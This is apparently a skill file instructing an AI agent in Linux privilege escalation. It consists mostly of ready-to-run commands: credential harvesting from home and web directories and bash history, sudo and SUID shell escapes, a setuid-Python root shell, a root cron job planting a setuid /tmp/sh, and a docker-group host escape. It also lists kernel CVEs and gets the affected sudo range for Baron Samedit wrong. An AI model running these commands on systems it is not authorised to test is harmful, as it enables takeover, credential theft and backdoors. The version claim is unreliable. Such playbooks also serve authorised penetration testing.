---
name: privesc-linux
description: Linux PE: SUID, sudo, cron, caps, kernel exploits
---

# Linux privilege escalation

## Enumerate (do this once, save the output)

- `id; uname -a; cat /etc/os-release; sudo -l`
- SUID: `find / -perm -4000 -type f 2>/dev/null`
- Capabilities: `getcap -r / 2>/dev/null`
- Cron: `ls -la /etc/cron* /var/spool/cron/crontabs 2>/dev/null; cat
  /etc/crontab`; writable scripts in cron paths are a hit.
- Services: `systemctl list-units --type=service`, world-writable unit
  files or exec paths.
- Credentials: `grep -RiE "pass(word)?|secret|token" /home /var/www
  2>/dev/null | head -50`; `cat ~/.bash_history`.
- Automated: `linpeas.sh` and `linux-exploit-suggester` if allowed.

## Exploit the usual ones

- SUID with GTFOBins: e.g. `find`, `vim`, `nmap`, `bash -p` -> run
  `./<binary>` then `sh -p`. `sudo` itself: `sudo -l` list, look for
  `(ALL) NOPASSWD`.
- sudo wildcard/command: e.g. `sudo awk 'BEGIN{system("/bin/sh")}'`,
  `sudo vim -c ':!/bin/sh'`.
- Capability: `cap_setuid+ep` -> `python3 -c 'import os; os.setuid(0);
  os.system("/bin/sh")'`; `cap_dac_read_search` -> read any file.
- Cron: write `*/1 * * * * root cp /bin/sh /tmp/sh && chmod +s /tmp/sh`.
- Kernel: match `uname -r` to a known local PE (DirtyPipe CVE-2022-0847,
  PwnKit for pkexec, Baron Samedit for sudo <= 1.9.15p8).
- Docker group member: `docker run -v /:/mnt --rm -it alpine chroot /mnt sh`.

## Output

The vector, the command that proved it, and the new `id` output.

## Harness

- Load with `skill_view`; the prompt lists only name and description.
- Tools this skill names: `read`, `write`, `list`.
- Writes inside the workspace run directly; writes outside it and to engine-
  owned files ask first.
- Done means the Output section above is filled from real command output, not
  summarised.
